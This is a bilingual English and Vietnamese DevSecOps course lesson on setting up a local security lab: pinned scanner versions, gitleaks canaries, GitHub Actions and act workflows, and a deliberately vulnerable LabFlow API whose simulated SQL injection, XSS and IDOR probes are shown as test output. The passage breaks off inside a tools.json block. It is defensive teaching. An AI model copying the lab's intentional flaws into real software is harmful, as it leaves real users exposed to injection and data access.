<p>Look at its <code>on:</code> block: only <code>pull_request</code> and <code>workflow_dispatch</code> (a manual start button). There is no <code>push</code>, so after you push this file <strong>nothing runs by itself</strong>, even with Actions enabled. First enable Actions in the fork’s <strong>Actions</strong> tab, then put the file on the fork’s <strong>default branch</strong> (the branch GitHub shows first, usually <code>main</code>). With <code>dso-lab</code> and <code>spring-petclinic</code> side by side:</p>
<pre><code class="language-bash">cd ../spring-petclinic
git switch main
mkdir -p .github/workflows
cp ../dso-lab/java-fork/lab-java.yml .github/workflows/
git add .github/workflows/lab-java.yml
git commit -m "ci: add lab-java"
git push origin main
cd ../dso-lab</code></pre>
<p>Then start it in one of two ways:</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Way A</span><span class="lz-t">Run by hand</span><span class="lz-d">Fork → <strong>Actions</strong> tab → <strong>lab-java</strong> in the left list → <strong>Run workflow</strong> → choose the branch → <strong>Run workflow</strong>. The button needs the file on the default branch.</span></div>
<div class="lz-step"><span class="lz-k">Way B</span><span class="lz-t">Pull request inside the fork</span><span class="lz-d">Push a new branch with any small change and open a pull request. Check that the <em>base repository</em> is <code>YOUR_NAME/spring-petclinic</code>, not <code>spring-projects/spring-petclinic</code>.</span></div></div>
<div class="callout warn"><p><strong>Not run in this lesson — done when:</strong> the Actions tab of your fork shows a <strong>lab-java</strong> run with a green tick, its job <code>build</code> succeeded, and the log of the <code>./mvnw</code> step ends with <code>BUILD SUCCESS</code>. The tab may also list workflows that came with PetClinic; the one to check here is <code>lab-java</code>.</p></div>
<p>Back in <code>dso-lab</code>, lint both workflow files:</p>
<pre><code class="language-bash">actionlint -no-color .github/workflows/lab.yml java-fork/lab-java.yml
shellcheck verify-download.sh</code></pre>
<div class="out">$ actionlint -no-color .github/workflows/lab.yml java-fork/lab-java.yml
exit code: 0
$ shellcheck verify-download.sh
exit code: 0</div>
<p>Silence and exit code 0 mean the linters have nothing to say. You trust that silence only because step 5 showed them shouting. Linting does not run the workflow: neither file has been executed on a GitHub runner for this lesson.</p>
<p><strong>act</strong> reads your workflow files and runs the jobs in Docker containers on your own machine, like a dress rehearsal before the real show. <code>act -l</code> only lists what would run and needs no container:</p>
<pre><code class="language-bash">act -l</code></pre>
<div class="out">$ act -l
…
Stage  Job ID   Job name  Workflow name  Workflow file  Events           
0      target   target    lab            lab.yml        push,pull_request
0      secrets  secrets   lab            lab.yml        pull_request,push
exit code: 0</div>
<p>Version 0.2.94 on the authoring machine. The lines replaced by “…” are start-up notices. On Apple Silicon, act suggests <code>--container-architecture linux/amd64</code>. Create <code>.actrc</code> so act knows which image stands in for <code>ubuntu-24.04</code>:</p>
<p>File <code>.actrc</code>:</p>
<pre><code class="language-text">-P ubuntu-24.04=catthehacker/ubuntu:act-24.04</code></pre>
<pre><code class="language-bash">act -n pull_request
act pull_request -j target</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (act needs Docker, which is not used on the authoring machine) — on your machine you should see:</strong> <code>-n</code> is a dry run that creates no container; the second command pulls the image (large, only the first time) and runs the job <code>target</code>. The last step of that job should print <code>LAB OK</code>. act also fetches the actions named by <code>uses:</code>, so it needs the network. <strong>Done when</strong> the job ends successfully locally, and then also in the Actions tab after you push.</p></div>
<table><thead><tr><th></th><th>act on your laptop</th><th>GitHub-hosted runner</th></tr></thead><tbody><tr><td>Machine</td><td>A Docker container</td><td>A full virtual machine</td></tr>
<tr><td>Installed tools</td><td>Default images are intentionally incomplete</td><td>A large preinstalled set</td></tr>
<tr><td>GITHUB_TOKEN</td><td>Not provided automatically</td><td>Created for each job</td></tr>
<tr><td>Use it for</td><td>Quick feedback on syntax and shell steps</td><td>The verdict that counts</td></tr></tbody></table>
<div class="callout warn"><p>act executes the code of every action in the workflow on your machine, with access to Docker. Run only workflows you have read. If a job needs a secret, pass a <strong>fake</strong> one; act reads a file named <code>.secrets</code> by default, which is why <code>.gitignore</code> lists it.</p></div>
<h3>Commit, push, and when something goes wrong</h3>
<pre><code class="language-bash">git add .
git commit -m "chore: add devsecops lab workflow"
git remote add origin https://github.com/YOUR_NAME/dso-lab.git
git push -u origin main</code></pre>
<p>Make <code>dso-lab</code> a <strong>private</strong> repository: it contains deliberately vulnerable code that someone else might copy or deploy by mistake. Private repositories use your Actions minutes quota; check your plan.</p>
<table><thead><tr><th>Symptom</th><th>Likely cause</th><th>What to do</th></tr></thead><tbody><tr><td><code>server did not start</code></td><td>Port 20350 is busy.</td><td><code>PORT=20351 node smoke.mjs --expect 3</code></td></tr>
<tr><td><code>No such built-in module: node:sqlite</code></td><td>Node is too old.</td><td>Install Node 22.18 or newer.</td></tr>
<tr><td>A tool you installed shows MISSING</td><td>The terminal has not seen the new PATH (the list of folders searched for commands).</td><td>Open a new terminal; run the version command by hand.</td></tr>
<tr><td><code>lab-java</code> never runs, although Actions are enabled</td><td>It has no <code>push</code> trigger.</td><td>File on the default branch → Actions → lab-java → Run workflow, or open a pull request inside the fork (step 9).</td></tr>
<tr><td>Fork has no workflow runs</td><td>Actions are not enabled on the fork.</td><td>Actions tab → enable.</td></tr>
<tr><td>act skips the job</td><td>No image mapped to the runner label.</td><td>Check <code>.actrc</code>.</td></tr></tbody></table>
<h3>cuongthai.com today, and when this much lab is too much</h3>
<p>Today cuongthai.com builds Docker images on a home machine, pushes them to a registry (GHCR), and a script <code>deploy-nha.sh</code> swaps containers on one VPS. GitHub Actions runs lint and type checks; secrets sit in an <code>.env</code> file on the server. There is no separate security lab. What this lesson adds that it can use straight away: a written list of tool versions, and a canary that proves a check still fires.</p>
<p>You do <strong>not</strong> need all of this for every project. For a solo app on one VPS, a sensible start is secret scanning plus a dependency check in CI. Add SAST when the code grows or others contribute, a DAST target when you have a disposable test environment, signing when someone besides you consumes your images. act is optional: if pushing to a branch gives feedback quickly enough, skip it.</p>
<h3>How it is done at work</h3>
<p>In your first week as a DevOps intern, you will usually <em>not</em> choose tools. You get a laptop and a setup document, and the pipeline already exists, possibly on Jenkins, GitLab or Azure DevOps because the customer chose it. Typical habits worth recognising:</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Versions</span><span class="lz-v">Tool versions are fixed in the repository or in a shared runner image, so every machine gives the same verdict.</span></div>
<div class="lz-layer"><span class="lz-k">Source</span><span class="lz-v">Many companies only allow downloads through an internal mirror, and installing software may need approval. Ask before installing on a company laptop.</span></div>
<div class="lz-layer"><span class="lz-k">Permission</span><span class="lz-v">Scanning a customer system without written permission is not allowed. DAST runs on an environment agreed for testing.</span></div>
<div class="lz-layer"><span class="lz-k">Pipeline</span><span class="lz-v">Least-privilege tokens, actions pinned by SHA, throw-away runners, secrets fetched at run time (for example through OIDC) instead of stored.</span></div>
<div class="lz-layer"><span class="lz-k">Findings</span><span class="lz-v">Only serious new findings block; the rest are tracked with an owner and a deadline. Exceptions expire and have an approver.</span></div></div>
<p>A useful first-week question for your mentor: “How do we know the security checks are actually running on this repository?” It is the canary idea, said politely. The people side is in <a href="/courses/devsecops/learn?lessonSlug=dso-1-4-champions">lesson 1.4 (security champions)</a>; the gate rules are in <a href="/courses/devsecops/learn?lessonSlug=dso-9-2-cong">lesson 9.2</a>.</p>
<h3>Interviewers will ask</h3>
<div class="callout ok"><p><strong>Intern/fresher — “Where would you practise security testing?”</strong></p><p>On a deliberately vulnerable app I run myself, bound to 127.0.0.1, with fake data; never on a system I have no permission for.</p><p><strong>Follow-up:</strong> Why bind to 127.0.0.1? Because otherwise others on the network can use the vulnerable app.</p><p><strong>Common mistake:</strong> Naming a real website you “tried a bit”.</p></div>
<div class="callout ok"><p><strong>Intern/fresher — “The scanner says no findings. Are we safe?”</strong></p><p>No. It means its rules found nothing in what it looked at. I would check that it ran, on which files, with which rules, and keep a planted canary.</p><p><strong>Follow-up:</strong> How could a scan be green by mistake? A custom config that replaced the default rules, a wrong folder, or an exit code swallowed by the script.</p><p><strong>Common mistake:</strong> Saying “green means secure”.</p></div>
<div class="callout ok"><p><strong>1–2 years — “How do you add a third-party tool to CI safely?”</strong></p><p>Pin the exact version or digest or commit SHA, verify checksum and signature, give the job minimal permissions and no secrets it does not need, and update deliberately.</p><p><strong>Follow-up:</strong> Why is a checksum alone not enough? Someone who can replace the file may replace the checksum list too.</p><p><strong>Common mistake:</strong> Using the newest tag so that “we always have the latest fixes”.</p></div>
<div class="callout ok"><p><strong>3+ years — “A scanner we use was compromised. What do you do first?”</strong></p><p>Stop the affected runs; list which pipelines ran the bad version in the exposure window; rotate every secret those jobs could read; then check logs for use of those secrets, and pin a safe version.</p><p><strong>Follow-up:</strong> Why rotate before investigating? Investigation takes time and the stolen secret works all that time.</p><p><strong>Common mistake:</strong> Only upgrading the tool and closing the ticket.</p></div>
<h3>🧪 Practice (15–20 min)</h3>
<p>Start from the lab you built above: <code>dso-lab</code> is committed and pushed to your private repository, and <code>app/handlers.mjs</code> is the broken version.</p>
<div class="callout ok"><ol><li>Run <code>node check-tools.mjs</code>; install whatever is MISSING that your machine allows, and fill the versions into <code>tools.json</code>. Commit that file <strong>on its own, now</strong>: <code>git add tools.json</code> then <code>git commit -m "chore: pin tool versions"</code>.</li><li>Run <code>node canary-secrets.mjs</code>. Then add a fifth entry to <code>configs</code>: your own rule with <code>useDefault = false</code> under <code>[extend]</code>. Guess the result before running.</li><li>Run <code>node smoke.mjs --expect 3</code>, fix only the IDOR in <code>app/handlers.mjs</code>, and run <code>node smoke.mjs --expect 2</code>.</li><li>Commit the fix <strong>separately</strong>: <code>git commit app/handlers.mjs -m "fix: idor"</code>. Then <code>git push</code>, open the Actions tab and read the log of both jobs. The job <code>target</code> should now fail, because it expects 3 flaws.</li><li>Undo only the fix with <code>git revert --no-edit HEAD</code> (a new commit that reverses the latest one), then <code>git push</code> again.</li></ol><p><strong>Done when:</strong> <code>check-tools.mjs</code> shows gitleaks, ShellCheck and actionlint installed; step 3 prints <code>expected 2, found 2 -&gt; LAB OK</code>; both jobs are green after the revert; and <code>tools.json</code> still holds the versions you filled in.</p></div>
<p>Why two commits: <code>git revert HEAD</code> reverses <em>everything</em> in the latest commit. If the versions and the fix shared one commit, the revert would also wipe the versions.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Commit 1</span><span class="lz-t">pin tool versions</span><span class="lz-d">Only <code>tools.json</code>. Stays.</span></div>
<div class="lz-step"><span class="lz-k">Commit 2</span><span class="lz-t">fix: idor</span><span class="lz-d">Only <code>app/handlers.mjs</code>. Push → <code>target</code> red.</span></div>
<div class="lz-step"><span class="lz-k">Commit 3</span><span class="lz-t">revert of commit 2</span><span class="lz-d">The flaw is back, the versions remain. Push → green.</span></div></div>
<h4>Solutions (read after you have tried)</h4>
<p><strong>Step 2.</strong> The fifth entry, placed just above <code>broken config file</code>:</p>
<pre><code class="language-javascript">  'useDefault = false': &#96;[extend]&#92;nuseDefault = false&#92;n&#92;n&#36;{ownRule}&#96;,</code></pre>
<div class="out">$ node canary-secrets.mjs
built-in rules           exit=1  1 finding(s)
own config, no [extend]  exit=0  0 finding(s)
own config + useDefault  exit=1  1 finding(s)
useDefault = false       exit=0  0 finding(s)
broken config file       exit=1  no report
exit code: 0</div>
<p>The new row is <code>useDefault = false</code>: exit 0, 0 findings. The default rules are not loaded, so the only rule is yours, and <code>LABFLOW_…</code> (the word followed by 8 digits) does not match the fake token. The scan is green while the token is still in the file, the same result as row 2.</p>
<p><strong>Step 3.</strong> The IDOR fix changes one function. Add the owner to the condition and pass <code>userId</code> in:</p>
<pre><code class="language-javascript">export function getBooking(db, id, userId) {
  return db.prepare('SELECT id, room, user_id, note FROM bookings WHERE id = ? AND user_id = ?').get(id, userId);
}</code></pre>
<div class="out">$ node smoke.mjs --expect 2
MÔ PHỎNG (không phải OWASP ZAP thật) — quy tắc theo owasp.org/www-project-top-ten
normal search "Lab" -&gt; ["Lab 301","Lab 402"]
FOUND  SQL injection  rooms returned: ["Lab 301","Lab 402","Server room"]
FOUND  reflected XSS  body: &lt;h1&gt;Results for &lt;i data-probe&gt;&lt;/h1&gt;
clean  IDOR           user 1 reads booking 2 -&gt; HTTP 404
2 finding(s)
expected 2, found 2 -&gt; LAB OK
exit code: 0</div>
<p>Booking 2 belongs to user 2. When user 1 asks for it, <code>WHERE id = ? AND user_id = ?</code> matches no row, so the server answers 404. The other two flaws are untouched, hence 2 findings.</p>
<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">Fork</span><span class="v">Your own copy of another repository on GitHub.</span></div>
<div class="kv"><span class="k">Pinning</span><span class="v">Fixing an exact version, digest or commit instead of a moving name.</span></div>
<div class="kv"><span class="k">Checksum</span><span class="v">A fingerprint of a file’s contents.</span></div>
<div class="kv"><span class="k">Signature</span><span class="v">A separate value made from data with a private key, checked with the public key.</span></div>
<div class="kv"><span class="k">Canary</span><span class="v">A planted flaw that proves a check still fires.</span></div>
<div class="kv"><span class="k">Target</span><span class="v">An application you are allowed to attack.</span></div>
<div class="kv"><span class="k">Runner</span><span class="v">The machine that executes a workflow job.</span></div>
<div class="kv"><span class="k">Exit code</span><span class="v">The number a program returns; 0 means success to CI.</span></div></div>
<h3>📌 Summary</h3>
<ul><li>The lab has four corners: sample repositories, scanners, a target on 127.0.0.1, and a workflow.</li><li>Only fake data and fake keys; only targets you own.</li><li>Security tools are supply chain too: record versions, verify downloads, pin.</li><li>Installed is not working: a canary shows that a scanner really reports.</li><li>A security test needs a control check, or “block everything” looks like a fix.</li><li>act is a rehearsal; the real runner gives the verdict.</li></ul>
<p>Next: <a href="/courses/devsecops/learn?lessonSlug=dso-0-2-lab">Chapter 0 lab + project milestone 0</a>. Related: <a href="/courses/github-actions/learn?lessonSlug=ga-14-2-bao-mat-chuoi-cung-ung">GitHub Actions supply-chain security</a> and <a href="/courses/docker/learn?lessonSlug=dk-3-2-tag-digest">tags move, digests do not</a>.</p>
<a class="link-card" href="https://github.com/spring-projects/spring-petclinic" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Spring PetClinic</span><span class="lc-sub">The sample you fork: how to run it and which Java it needs.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/pull-requests/collaborating-with-pull-requests/working-with-forks/fork-a-repo" target="_blank" rel="noopener">
  <span class="lc-ico">🍴</span>
  <span class="lc-body"><span class="lc-title">GitHub — Fork a repository</span><span class="lc-sub">Forking and keeping a fork in sync.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">GitHub — Events that trigger workflows</span><span class="lc-sub">Includes the section on workflows in forked repositories.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Install, commands, configuration and the project status note.</span></span>
</a>
<a class="link-card" href="https://docs.semgrep.dev/getting-started/quickstart-ce" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">Semgrep — Quickstart</span><span class="lc-sub">Install and scan without an account.</span></span>
</a>
<a class="link-card" href="https://trivy.dev/docs/latest/getting-started/installation/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Trivy — Installation</span><span class="lc-sub">Official install routes per system.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-69fq-xp46-6x23" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">GHSA-69fq-xp46-6x23</span><span class="lc-sub">The March 2026 Trivy compromise: affected versions and remediation.</span></span>
</a>
<a class="link-card" href="https://oss.anchore.com/docs/installation/syft/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">Syft — Installation</span><span class="lc-sub">Official install commands, including Windows.</span></span>
</a>
<a class="link-card" href="https://docs.sigstore.dev/logging/overview/" target="_blank" rel="noopener">
  <span class="lc-ico">📒</span>
  <span class="lc-body"><span class="lc-title">Sigstore — Rekor transparency log</span><span class="lc-sub">What the public log is, before you sign anything.</span></span>
</a>
<a class="link-card" href="https://docs.sigstore.dev/cosign/system_config/installation/" target="_blank" rel="noopener">
  <span class="lc-ico">✍️</span>
  <span class="lc-body"><span class="lc-title">cosign — Installation</span><span class="lc-sub">Install and verify cosign itself.</span></span>
</a>
<a class="link-card" href="https://github.com/rhysd/actionlint" target="_blank" rel="noopener">
  <span class="lc-ico">🧹</span>
  <span class="lc-body"><span class="lc-title">actionlint</span><span class="lc-sub">Checks done on workflow files.</span></span>
</a>
<a class="link-card" href="https://shellcheck.net/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">ShellCheck</span><span class="lc-sub">Paste a script and learn each warning.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-juice-shop/" target="_blank" rel="noopener">
  <span class="lc-ico">🧃</span>
  <span class="lc-body"><span class="lc-title">OWASP Juice Shop</span><span class="lc-sub">The Node.js practice target.</span></span>
</a>
<a class="link-card" href="https://github.com/WebGoat/WebGoat" target="_blank" rel="noopener">
  <span class="lc-ico">🐐</span>
  <span class="lc-body"><span class="lc-title">OWASP WebGoat</span><span class="lc-sub">The Java practice target, with its safety warnings.</span></span>
</a>
<a class="link-card" href="https://nektosact.com/installation/index.html" target="_blank" rel="noopener">
  <span class="lc-ico">🎬</span>
  <span class="lc-body"><span class="lc-title">act — Installation</span><span class="lc-sub">Install act on each system.</span></span>
</a>
<a class="link-card" href="https://nektosact.com/usage/runners.html" target="_blank" rel="noopener">
  <span class="lc-ico">🖥️</span>
  <span class="lc-body"><span class="lc-title">act — Runners</span><span class="lc-sub">Image choices and how they differ from GitHub runners.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 0 · Bài 0.1 · Dựng lab</span>
<h2>Lab chỉ sẵn sàng khi bạn đã thấy từng công cụ bắt được một thứ, không phải khi nó đã được cài</h2>
<p class="lead">Tập bảo mật ở đâu cho không hại ai, và làm sao biết một máy quét báo “không thấy gì” là nó có nhìn thật? Bạn sẽ dựng một thư mục dùng cho cả khoá: một repo mẫu, công cụ ghim phiên bản, một ứng dụng cố ý hỏng và một workflow GitHub Actions.</p>
<h3>Nhìn bức tranh trước: bốn góc của lab</h3>
<p>Hãy nghĩ tới phòng thí nghiệm hoá ở trường. Có bàn làm việc, dụng cụ đo, tủ hút giữ thứ nguy hiểm ở bên trong, và sổ ghi chép. Lab bảo mật cũng có đúng bốn thứ đó. <strong>Repository</strong> (repo, kho mã: thư mục dự án được Git ghi lịch sử) là cái bàn. <strong>Scanner</strong> (máy quét: chương trình đi tìm lỗi) là dụng cụ đo. <strong>Target</strong> (mục tiêu: ứng dụng bạn được phép tấn công) nằm trong tủ hút, tức là chỉ trên máy bạn. <strong>CI</strong> (continuous integration, tích hợp liên tục: máy chủ chạy các phép kiểm mỗi lần mã được đẩy lên) là cuốn sổ không bao giờ quên bước nào.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Repo mẫu</div><div class="lz-nsub">Một bản fork của Spring PetClinic (Java) và <code>dso-lab</code> của riêng bạn (Node.js).</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Máy quét tại máy</div><div class="lz-nsub">gitleaks, Semgrep, Trivy, Syft, cosign, thêm ShellCheck và actionlint.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Bia tập</div><div class="lz-nsub">Một API LabFlow tí hon tự viết; OWASP Juice Shop hoặc WebGoat chạy trong Docker.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Tự động hoá</div><div class="lz-nsub">Một workflow GitHub Actions, và <code>act</code> để thử nó ngay tại máy.</div></div></div></div>
<p>Cây thư mục sau khi dựng xong (nội dung từng tệp có ở dưới):</p>
<pre><code class="language-text">dso-lab/
  tools.json  check-tools.mjs  verify-download.sh  canary-secrets.mjs  smoke.mjs
  app/        server.mjs  handlers.mjs  handlers.fixed.mjs  probe.mjs
  canary/     bad-workflow.yml  bad-script.sh
  rules/      lab-semgrep.yml
  java-fork/  lab-java.yml
  .github/workflows/lab.yml
  .actrc  .gitignore  targets.compose.yml</code></pre>
<p>Bài có ba loại nội dung, và luôn được ghi rõ. Ô kết quả là output <strong>chạy thật</strong> trên máy soạn (macOS arm64, Node 26.8.1); phiên bản và thời gian trên máy bạn sẽ khác. Lệnh đi kèm câu “Chưa chạy trong bài” là để bạn gõ. Thứ gì ghi <strong>MÔ PHỎNG</strong> là mã tự viết bắt chước một công cụ, không phải công cụ đó.</p>
<h3>Luật an toàn, đặt trước lệnh đầu tiên</h3>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Luật 1 — mục tiêu</span><span class="lz-v">Chỉ quét và tấn công thứ chạy trên <code>127.0.0.1</code> (chính máy bạn) hoặc thứ bạn sở hữu và được phép thử. Web của trường hay công ty không phải bia tập.</span></div>
<div class="lz-layer"><span class="lz-k">Luật 2 — dữ liệu</span><span class="lz-v">Chỉ dữ liệu giả và khoá giả. Không bao giờ có khoá API, cơ sở dữ liệu hay hộp thư thật trong thư mục lab.</span></div>
<div class="lz-layer"><span class="lz-k">Luật 3 — mạng</span><span class="lz-v">Ứng dụng có lỗ chỉ nghe trên 127.0.0.1, để người ngồi cạnh dùng chung Wi-Fi quán cà phê không chạm tới được.</span></div>
<div class="lz-layer"><span class="lz-k">Luật 4 — công cụ</span><span class="lz-v">Máy quét cũng là phần mềm của người lạ. Lấy từ nguồn chính thức và ghi lại phiên bản.</span></div></div>
<div class="note-ct">Luật 2 đến từ một ngày có thật. Ngày 10/10/2026, việc test/dev trên máy cá nhân chạy với khoá R2 thật của cuongthai.com: rác test nằm trên bucket production và phải dọn tay 98 tệp; một lượt chạy tự động còn gửi email báo cáo thật, hàng chục thư bị trả về từ địa chỉ giả. Cách sửa là “hộp cát” cho lưu trữ và email khi không phải production. Lab không chạm được đồ thật thì không lặp lại được chuyện đó.</div>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bảo mật web 0.1 — Phòng thí nghiệm an toàn</a>: chỉ tấn công trong lab cô lập của chính mình. Bài này đi tiếp phía <em>đường ống</em>: phiên bản công cụ, bằng chứng máy quét có nổ, và workflow.</p></div>
<h3>Bước 1: hai repo mẫu (Java thì fork, Node.js thì tự dựng)</h3>
<p><strong>Fork</strong> (tách nhánh kho: tạo bản sao của kho người khác dưới tài khoản GitHub của bạn) giống photo một cuốn giáo trình: bạn gạch xoá thoải mái trên bản của mình, bản gốc vẫn sạch. Phía Java dùng <code>spring-projects/spring-petclinic</code>, ứng dụng mẫu chính thức của Spring. Mở trang đó, bấm <strong>Fork</strong>, rồi clone bản <em>của bạn</em> (thay <code>YOUR_NAME</code>):</p>
<pre><code class="language-bash">git clone https://github.com/YOUR_NAME/spring-petclinic.git
cd spring-petclinic
./mvnw spring-boot:run -Dspring-boot.run.arguments=--server.port=8085</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không tải được thư viện Maven) — trên máy bạn, cần thấy:</strong> Maven tải thư viện, rồi ứng dụng trả lời ở <code>http://localhost:8085</code>. README của dự án yêu cầu Java 17 trở lên (bản JDK đầy đủ). <strong>Đạt khi</strong> trang chủ PetClinic mở được.</p></div>
<p>Cổng 8085 là cố ý: PetClinic mặc định dùng 8080, mà WebGoat ở dưới cũng cần 8080.</p>
<p>Phía Node.js không cần fork gì. Tạo một repo rỗng tên <code>dso-lab</code> rồi tự viết các tệp trong bài vào đó. Gõ tay là chủ ý: các chương sau sẽ bắt bạn quét thứ mã mà bạn hiểu từng dòng.</p>
<pre><code class="language-bash">mkdir dso-lab &amp;&amp; cd dso-lab
git init -b main
mkdir -p app canary rules java-fork .github/workflows</code></pre>
<p>Tệp <code>.gitignore</code>:</p>
<pre><code class="language-text">.env
.secrets
*.key
tmp/</code></pre>
<p><code>.gitignore</code> liệt kê thứ Git không được ghi lại. Tạo nó <strong>trước</strong> commit đầu tiên: bỏ qua một tệp đã commit rồi thì nó vẫn còn trong lịch sử.</p>
<div class="callout warn"><p>Fork có hai điều hay làm người mới ngạc nhiên, cả hai có trong tài liệu GitHub. Một: workflow <strong>không</strong> chạy ở repo fork cho tới khi bạn bật Actions trong tab <strong>Actions</strong> của nó. Hai, về bí mật, và chỉ đúng cho một trường hợp: <strong>pull request từ fork gửi vào repo gốc</strong> với sự kiện <code>pull_request</code>. Lượt chạy đó không nhận secrets (bí mật) của repo gốc, và <code>GITHUB_TOKEN</code> thường chỉ đọc. Điều này <em>không</em> có nghĩa fork của bạn không dùng được bí mật: push trong fork của bạn vẫn dùng secrets bạn đặt ở fork.</p></div>
<table><thead><tr><th>Chuyện xảy ra</th><th>Chạy ở đâu</th><th>Bí mật nào</th></tr></thead><tbody><tr><td>Bạn push trong fork của mình</td><td>Fork của bạn</td><td>Những cái bạn đặt ở fork</td></tr>
<tr><td>Pull request từ fork của bạn vào repo gốc (<code>pull_request</code>)</td><td>Repo gốc</td><td>Không có secrets của repo gốc; <code>GITHUB_TOKEN</code> thường chỉ đọc</td></tr></tbody></table>
<p>Bật Actions là cần nhưng chưa chắc đủ: sự kiện khai trong workflow còn phải khớp với việc bạn làm. Workflow Java của bài này không tự chạy khi push; bước 9 chỉ cách chạy nó.</p>
<h3>Bước 2: cài công cụ — mỗi cái trả lời một câu hỏi</h3>
<p><strong>SAST</strong> (phân tích mã tĩnh) đọc mã của bạn mà không chạy, như thầy chấm bài trên giấy. <strong>SCA</strong> (phân tích thành phần phần mềm) soát thư viện lấy của người khác, như soát hạn dùng từng nguyên liệu mua ngoài. <strong>SBOM</strong> (bảng kê thành phần phần mềm) là dòng “thành phần” in trên bao bì. <strong>Signing</strong> (ký số) là tem niêm phong. Hôm nay chưa cần giỏi cái nào; chỉ cần cài được và truy được nguồn.</p>
<table><thead><tr><th>Công cụ</th><th>Câu hỏi nó trả lời</th><th>macOS (Homebrew)</th><th>Dùng từ</th></tr></thead><tbody><tr><td>gitleaks</td><td>Tệp hay lịch sử của tôi có bí mật không?</td><td><code>brew install gitleaks</code></td><td>Ch. 2</td></tr>
<tr><td>Semgrep</td><td>Mã của tôi có mẫu nguy hiểm không?</td><td><code>brew install semgrep</code></td><td>Ch. 3</td></tr>
<tr><td>Trivy</td><td>Thư viện, ảnh, cấu hình có vấn đề đã biết không?</td><td><code>brew install trivy</code></td><td>Ch. 4–5</td></tr>
<tr><td>Syft</td><td>Trong phần mềm này có những gì?</td><td><code>brew tap anchore/syft</code> rồi <code>brew install syft</code></td><td>Ch. 7</td></tr>
<tr><td>cosign</td><td>Đây có đúng tệp người phát hành đã ký không?</td><td><code>brew install cosign</code></td><td>Ch. 7</td></tr>
<tr><td>ShellCheck, actionlint</td><td>Script và workflow có viết an toàn không?</td><td><code>brew install shellcheck actionlint</code></td><td>Ch. 8</td></tr>
<tr><td>act</td><td>Chạy workflow này tại máy thì sao?</td><td><code>brew install act</code></td><td>Ch. 0</td></tr></tbody></table>
<p><strong>Windows và Linux.</strong> Trên Windows, đường đỡ khổ nhất là WSL2 (môi trường Linux nằm trong Windows) rồi làm theo kiểu Linux: vài script ở đây là bash. Theo trang chính thức: Semgrep cài bằng <code>pipx install semgrep</code> (Python 3.10 trở lên) trên cả ba hệ; Syft có thêm <code>winget install Anchore.syft</code>; gitleaks, Trivy, cosign phát hành sẵn tệp chạy ở trang release; act liệt kê nhiều trình quản lý gói ở trang cài đặt. Hãy mở các thẻ nguồn ở cuối bài thay vì chép một dòng cài đặt từ blog lạ.</p>
<div class="callout danger"><p><strong>Máy quét lại chính là lối vào — Trivy, tháng 3/2026</strong> (advisory GHSA-69fq-xp46-6x23, CVE-2026-33634). Ngày 19/03/2026 một bản Trivy <code>v0.69.4</code> độc được phát hành, đồng thời hầu hết tag phiên bản của hai GitHub Action <code>trivy-action</code> và <code>setup-trivy</code> bị trỏ sang mã đánh cắp thông tin đăng nhập; ngày 22/03 xuất hiện ảnh <code>0.69.5</code>, <code>0.69.6</code> độc trên Docker Hub. Advisory liệt ảnh tham chiếu theo digest (mã băm của đúng ảnh đó) và công thức Homebrew chính thức vào nhóm không bị ảnh hưởng, và yêu cầu người bị ảnh hưởng xoay (đổi) mọi bí mật mà đường ống chạm tới được. Bài học: công cụ bảo mật chạy cùng tệp của bạn và thường cùng cả bí mật. Ghim nó như mọi thư viện khác.</p></div>
<p>Thêm một điều nên biết: README của gitleaks hiện ghi dự án đã hoàn tất tính năng, sau này chỉ còn bản vá bảo mật, và người bảo trì chuyển sang một công cụ khác. Dùng để học vẫn tốt. Thói quen cần mang theo: đọc trang đầu của một công cụ trước khi dựa vào nó.</p>
<h3>Bước 3: ghi phiên bản ra tệp, rồi để chương trình đối chiếu</h3>
<p>Khi bạn cùng nhóm nói “máy mình chạy qua mà”, câu hỏi đầu tiên là <em>bản nào</em>. <code>tools.json</code> là bảng thành phần của lab. <code>pinned</code> là phiên bản bạn chờ đợi (<strong>pin</strong>, ghim = chốt đúng một phiên bản thay vì “mới nhất”); <code>denied</code> là danh sách tuyệt đối không được chạy, ở đây là ba bản Trivy trong advisory. Chuỗi rỗng là chỗ bạn điền sau khi cài.</p>
<p>Tệp <code>tools.json</code>:</p>
<pre><code class="language-json">{
  "pinned": {
    "git": "",
    "gitleaks": "8.30.1",
    "shellcheck": "0.11.0",
    "actionlint": "1.7.12",
    "openssl": "",
